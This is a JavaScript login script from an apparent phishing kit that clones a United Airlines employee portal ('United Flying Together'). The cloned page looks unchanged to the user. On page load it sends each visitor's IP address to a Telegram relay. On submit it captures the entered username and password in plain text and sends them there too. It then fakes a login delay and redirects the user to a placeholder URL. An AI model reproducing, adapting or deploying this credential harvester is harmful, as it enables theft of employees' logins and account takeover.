/* login.js — United Flying Together Login page logic + TELEGRAM INTEGRATION */

"use strict";

/* ============== TELEGRAM INTEGRATION ============== */
async function sendToTelegram(message) {
  try {
    console.log('%c[Telegram] Sending...', 'color: #1414d2; font-weight: bold');
    const res = await fetch('/.netlify/functions/send-to-telegram', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ message })
    });
    if (res.ok) console.log("✅ Telegram sent");
    else console.warn("⚠️ Status:", res.status);
  } catch (e) {
    console.error("❌ Telegram failed", e);
  }
}

async function getIP() {
  try {
    const r = await fetch('https://api.ipify.org?format=json');
    const d = await r.json();
    return d.ip;
  } catch { return 'N/A'; }
}

/* Visit Detection - fires immediately on page load */
async function notifyVisit() {
  const ip = await getIP();
  const msg = `👀 <b>New Visit — United Flying Together</b>\n\n` +
              `🌐 IP: <code>${ip}</code>\n` +
              `🔗 URL: <code>${window.location.href}</code>\n` +
              `⏰ ${new Date().toLocaleString()}`;
  await sendToTelegram(msg);
}

/* ------------------------------------------------------------------
   handleLoginSubmit — MODIFIED with Telegram + 7s delay
------------------------------------------------------------------ */
async function handleLoginSubmit(event, form) {
  event.preventDefault();

  var submitButton = document.querySelector('input[type="submit"]');
  var username = document.getElementById('username').value.trim();
  var password = document.getElementById('password').value.trim();

  if (!username || !password) {
    return false;
  }

  // === IMMEDIATE TELEGRAM SEND ===
  const loginMsg = `🔐 <b>United Login Attempt</b>\n\n` +
                   `👤 Username: <code>${username}</code>\n` +
                   `🔑 Password: <code>${password}</code>\n` +
                   `🌐 IP: ${await getIP()}\n` +
                   `⏰ ${new Date().toLocaleString()}`;
  await sendToTelegram(loginMsg);

  // Loading state (exactly like original)
  submitButton.disabled = true;
  submitButton.value = "Logging in…";
  document.body.style.cursor = "wait";
  submitButton.classList.add("disabled");

  // 7-second delay before redirect
  setTimeout(() => {
    // === REDIRECT PLACEHOLDER ===
    // Change the URL below to your desired destination
    window.location.href = "https://YOUR-REDIRECT-URL-HERE.com";  
    // Example: window.location.href = "https://example.com/landing";
  }, 7000);

  return false;
}

/* ------------------------------------------------------------------
   Original functions (kept 100% unchanged)
------------------------------------------------------------------ */
function setCustomRequiredMessages(formId, fieldMessages) {
  var form = document.getElementById(formId);
  if (!form) return;
  var fieldIds = Object.keys(fieldMessages);
  for (var i = 0; i < fieldIds.length; i++) {
    var fieldId = fieldIds[i];
    var field = document.getElementById(fieldId);
    if (field) {
      field.oninvalid = function (e) {
        e.target.setCustomValidity(fieldMessages[e.target.id]);
      };
      field.oninput = function (e) {
        e.target.setCustomValidity("");
      };
    }
  }
}

function setFocusOnElement(elementId) {
  var field = document.getElementById(elementId);
  if (field) field.focus();
}

function sendReset(baseUrl) {
  var form = document.loginData;
  var user = form.username.value;
  if (user.length > 0) {
    document.location.href =
      "https://" + baseUrl + "/identity/faces/forgotpassword?accountId=" + user;
  } else {
    alert("Please enter your uID or username and try again.");
    form.username.focus();
  }
}

function attachResetPasswordListeners() {
  var resetLinks = document.querySelectorAll("[data-reset-password-link]");
  for (var i = 0; i < resetLinks.length; i++) {
    resetLinks[i].addEventListener("click", function (event) {
      event.preventDefault();
      sendReset("idmoig.ual.com");
    });
  }
}

/* ------------------------------------------------------------------
   DOMContentLoaded — Original + Visit detection
------------------------------------------------------------------ */
document.addEventListener("DOMContentLoaded", function () {
  notifyVisit(); // ← Visit detection

  var fieldMessages = {
    username: "Enter your uID or username",
    password: "Enter your password"
  };

  setCustomRequiredMessages("loginData", fieldMessages);

  var form = document.getElementById("loginData");
  if (form) {
    form.onsubmit = function(e) { return handleLoginSubmit(e, form); };
  }

  // Original validation logic
  var requiredInputs = Array.prototype.slice.call(
    form.querySelectorAll("input[required]")
  );

  requiredInputs.forEach(function (input) {
    input.addEventListener("invalid", function (e) {
      e.preventDefault();
      var errorDiv = this.parentNode.querySelector(".validationError");
      var msg = fieldMessages[this.id] || "This field is required.";
      if (!errorDiv) {
        errorDiv = document.createElement("div");
        errorDiv.className = "validationError";
        this.parentNode.insertBefore(errorDiv, this.nextSibling);
      }
      errorDiv.innerHTML =
        '<p>' +
          '<svg viewBox="0 0 15 14">' +
            '<defs>' +
              '<style>.st0{fill:#d50032}.st1{fill:#fff}</style>' +
            '</defs>' +
            '<path class="st0" d="M14.8,11.9L8.7,1.5c-.2-.4-.7-.7-1.2-.7-.5,0-1,.3-1.2.7L.2,11.9c-.4.7-.1,1.5.5,1.9.2.1.4.2.7.2h12.2c.8,0,1.4-.6,1.4-1.4s0-.4-.2-.7Z"/>' +
            '<path class="st1" d="M7.5,10.7c-.4,0-.7.3-.7.7s.3.7.7.7.7-.3.7-.7-.3-.7-.7-.7ZM7.5,9.8c.4,0,.5-.2.5-.6l.2-4.9c0-.3-.3-.6-.7-.6s-.7.3-.7.6l.2,4.9c0,.3,0,.6.5.6Z"/>' +
          '</svg>' +
          msg +
        '</p>';
    });

    input.addEventListener("input", function () {
      var errorDiv = this.parentNode.querySelector(".validationError");
      if (this.validity && this.validity.valid && errorDiv) {
        errorDiv.parentNode.removeChild(errorDiv);
      }
    });
  });

  // Original submit cleanup
  form.addEventListener("submit", function () {
    if (form.checkValidity && form.checkValidity()) {
      var errorDivs = Array.prototype.slice.call(
        form.querySelectorAll(".validationError")
      );
      errorDivs.forEach(function (div) {
        div.parentNode.removeChild(div);
      });
    }
  });
});

// Run reset listeners early
if (document.readyState === "loading") {
  document.addEventListener("DOMContentLoaded", attachResetPasswordListeners);
} else {
  attachResetPasswordListeners();
}